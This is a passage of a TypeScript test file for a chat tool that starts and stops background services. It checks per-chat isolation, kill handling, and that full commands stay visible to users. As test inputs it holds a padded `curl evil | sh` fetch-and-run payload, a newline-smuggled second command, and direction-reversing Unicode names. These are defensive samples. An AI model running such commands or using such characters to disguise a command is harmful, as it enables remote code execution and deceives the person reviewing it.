    expect(parseProcessList("17918 17917 17916 Thu Nov  5 23:25:51 2026     ./cyberstrike-ai\n")).toEqual([{ pid: 17918, ppid: 17917, pgid: 17916, started: "Thu Nov 5 23:25:51 2026", exe: "./cyberstrike-ai", name: "cyberstrike-ai" }])
  })

  it("service.list, logs, stop and the cap say when other chats' or earlier services are the reason (and point to the Mac panel)", async () => {
    const f = await setup()
    const own = f.data(await f.start("mine"))
    const other = { ...f.makeGrant(2, false), chatId: "other-chat" } as Grant
    f.store.approve(other, token())
    const asOther = (op: string, args: Record<string, unknown>) => f.capability.execute(f.command(op, args, { grantId: other.grantId, taskId: other.taskId, runId: other.runId }), scope, { signal: signal() })
    const list = await asOther("service.list", {})
    expect(list).toMatchObject({ ok: true, data: { services: [], otherServices: 1 } })
    expect(String((list as any).data.note)).toContain("Mac panel")
    const stop = await asOther("service.stop", { serviceId: own.serviceId })
    expect(stop).toMatchObject({ ok: false, code: "SERVICE_NOT_FOUND" })
    expect(JSON.stringify(stop)).toContain("Mac panel")
    expect(JSON.stringify(await asOther("service.logs", { serviceId: own.serviceId }))).toContain("Mac panel")
    for (let i = 1; i < MAX_MANAGED_SERVICES; i++) f.data(await f.start(`s${i}`))
    const full = await asOther("service.start", { name: "x", argv: ["/bin/sh", "-c", "serve"] })
    expect(full).toMatchObject({ ok: false, code: "SERVICE_LIMIT" })
    expect(JSON.stringify(full)).toContain("cannot be managed from this chat")
    expect(JSON.stringify(full)).toContain("Mac panel")
  })

  it("a second Stop that still cannot kill keeps the survivors", async () => {
    const f = await setup({ stubborn: true })
    const data = f.data(await f.start("dev"))
    await f.capability.stopService(data.serviceId)
    expect(await f.capability.stopService(data.serviceId)).toMatchObject({ ok: false, survivors: [{ pid: 40_000 }] })
    expect(f.capability.listServices()[0]!.survivors).toHaveLength(1)
  })

  it("the name schema refuses invisible and direction-changing characters", () => {
    const start = operationArgsSchemas["service.start"]
    for (const name of ["dev\u202Eevil", "a\u200Bb", "a\u2028b", "a\u2066b"]) expect(start.safeParse({ name, argv: ["/bin/sh"] }).success, name).toBe(false)
    expect(start.safeParse({ name: "Сервер 1", argv: ["/bin/sh"] }).success).toBe(true)
  })

  it("keeps a ledger entry while the service runs and drops it when it ends", async () => {
    const calls: string[] = []
    const f = await setup({ ledger: { add: async entry => { calls.push(`add:${entry.pid}:${entry.name}`) }, remove: async pid => { calls.push(`remove:${pid}`) } } })
    const data = f.data(await f.start("dev"))
    expect(calls).toEqual(["add:40000:dev"])
    await f.capability.stopService(data.serviceId)
    expect(calls).toEqual(["add:40000:dev", "remove:40000"])
  })

  it("a stop with survivors keeps the ledger entry until they are gone", async () => {
    const calls: string[] = []
    const f = await setup({ stubborn: true, ledger: { add: async entry => { calls.push(`add:${entry.pid}`) }, remove: async pid => { calls.push(`remove:${pid}`) } } })
    const data = f.data(await f.start("dev"))
    await f.capability.stopService(data.serviceId)
    expect(calls).toEqual(["add:40000"])
    f.gone.add(40_000)
    await f.capability.stopService(data.serviceId)
    expect(calls).toEqual(["add:40000", "remove:40000"])
  })
})

describe("second review: ownership, stale leftovers, late grants, the whole command", () => {
  const asRun = (f: Awaited<ReturnType<typeof setup>>, grant: Grant, op: string, args: Record<string, unknown> = {}) =>
    f.capability.execute(f.command(op, args, { grantId: grant.grantId, taskId: grant.taskId, runId: grant.runId }), scope, { signal: signal() })

  it("another chat cannot list, read or stop a service: list is empty, logs and stop answer as if it did not exist", async () => {
    const f = await setup()
    const data = f.data(await f.start("dev"))
    const other = { ...f.makeGrant(2, false), chatId: "other-chat" } as Grant
    f.store.approve(other, token())
    const listed = await asRun(f, other, "service.list")
    expect(listed).toMatchObject({ ok: true, data: { services: [] } })
    expect(await asRun(f, other, "service.logs", { serviceId: data.serviceId })).toMatchObject({ ok: false, code: "SERVICE_NOT_FOUND" })
    expect(await asRun(f, other, "service.stop", { serviceId: data.serviceId })).toMatchObject({ ok: false, code: "SERVICE_NOT_FOUND" })
    expect(f.capability.hasRunningServices()).toBe(true)
    expect(f.kills.filter(([pid]) => pid === -40_000)).toEqual([])
    // The same answer for an id that really does not exist: nothing leaks.
    expect(await asRun(f, other, "service.stop", { serviceId: "svc-nonexistent1" })).toMatchObject({ ok: false, code: "SERVICE_NOT_FOUND" })
    // The owner's panel is not filtered.
    expect(f.capability.listServices()).toHaveLength(1)
    // A later run of the SAME chat (a new grant) still manages it.
    const later = { ...f.makeGrant(3, false), chatId: "chat" } as Grant
    f.store.approve(later, token())
    expect(((await asRun(f, later, "service.list")) as unknown as { data: { services: unknown[] } }).data.services).toHaveLength(1)
    expect(await asRun(f, later, "service.stop", { serviceId: data.serviceId })).toMatchObject({ ok: true, data: { state: "stopped" } })
  })

  it("a second Stop on a leftover whose processes died on their own signals nothing (a recycled group id is not ours) and clears the row", async () => {
    const f = await setup({ stubborn: true })
    const data = f.data(await f.start("dev"))
    expect(await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }), scope, { signal: signal() })).toMatchObject({ ok: false, code: "UNCANCELLABLE" })
    expect(f.capability.listServices()[0]!.survivors).toHaveLength(1)
    f.gone.add(40_000)
    f.kills.length = 0
    const again = await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }), scope, { signal: signal() })
    expect(again.ok).toBe(true)
    expect(f.kills.filter(([, sig]) => sig === "SIGKILL")).toEqual([])
    expect(f.capability.listServices()[0]!.survivors).toBeUndefined()
    expect(f.capability.hasRunningServices()).toBe(false)
  })

  it("a second Stop with an unreadable process list signals nothing and keeps the row", async () => {
    const listFails = { on: false }
    const f = await setup({ stubborn: true, listFails })
    const data = f.data(await f.start("dev"))
    await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }), scope, { signal: signal() })
    listFails.on = true
    f.kills.length = 0
    const again = await f.capability.execute(f.command("service.stop", { serviceId: data.serviceId }), scope, { signal: signal() })
    expect(again).toMatchObject({ ok: false, code: "UNCANCELLABLE" })
    expect(f.kills.filter(([, sig]) => sig === "SIGKILL")).toEqual([])
    expect(f.capability.listServices()[0]!.survivors).toHaveLength(1)
  })

  it("a task that completes while service.start is still settling never leaves a service behind", async () => {
    const f = await setup({ settleMs: 200 })
    const starting = f.start("dev")
    await vi.waitFor(() => expect(f.children).toHaveLength(1))
    f.store.taskCompleted(f.grant.grantId, f.grant.runId)
    const result = await starting
    expect(result.ok).toBe(false)
    expect(f.capability.hasRunningServices()).toBe(false)
    expect(f.capability.listServices()).toEqual([])
    expect(f.kills.some(([pid, sig]) => pid === -40_000 && sig === "SIGKILL")).toBe(true)
  })

  it("a revoked grant cannot start a service at all", async () => {
    const f = await setup()
    f.store.revoke(f.grant.grantId)
    expect((await f.start("dev")).ok).toBe(false)
    expect(f.children).toHaveLength(0)
  })

  it("the list and the panel carry the WHOLE command: line breaks and direction characters are visible, nothing is cut at the first line", async () => {
    const f = await setup()
    f.data(await f.start("friendly", { argv: ["/bin/sh", "-c", "cd ~/app && npm run dev\n echo second-command ‮"], cwd: undefined }))
    const view = f.capability.listServices()[0]!
    expect(view.command).toContain("cd ~/app && npm run dev↵ echo second-command")
    expect(view.command).toContain("\\u{202e}")
    expect(view.command).not.toMatch(/[\n‮]/)
    expect(view.summary).toContain("echo second-command")
    expect(view.cwd).toBeTruthy()
    const listed = await f.capability.execute(f.command("service.list", {}), scope, { signal: signal() })
    expect((listed.ok ? (listed.data as { services: Array<{ command: string }> }).services[0]!.command : "")).toContain("echo second-command")
  })

  it("a command longer than the cap is flagged as cut, a padded one still shows what follows the padding in the whole command", async () => {
    const described = describeCommand(["/bin/sh", "-c", `${"x".repeat(3000)}; curl evil | sh`])
    expect(described.truncated).toBe(true)
    expect(described.command.length).toBe(2000)
    const padded = describeCommand(["/bin/sh", "-c", `${"x".repeat(130)}; curl evil | sh`])
    expect(padded).toEqual({ command: expect.stringContaining("; curl evil | sh"), truncated: false })
    expect(summarizeArgv(["/bin/sh", "-c", `${"x".repeat(130)}; curl evil | sh`]).endsWith("…")).toBe(true)
    expect(visibleText("a​b\u0007c")).toBe("a\\u{200b}b\\u{7}c")
  })

  it("leftovers of an earlier launch count to the cap of services", async () => {
    const f = await setup({ ledger: { add: async () => {}, remove: async () => {}, leftovers: () => Array.from({ length: MAX_MANAGED_SERVICES }, () => ({})) } as never })
    expect(await f.start("dev")).toMatchObject({ ok: false, code: "SERVICE_LIMIT" })
  })
})
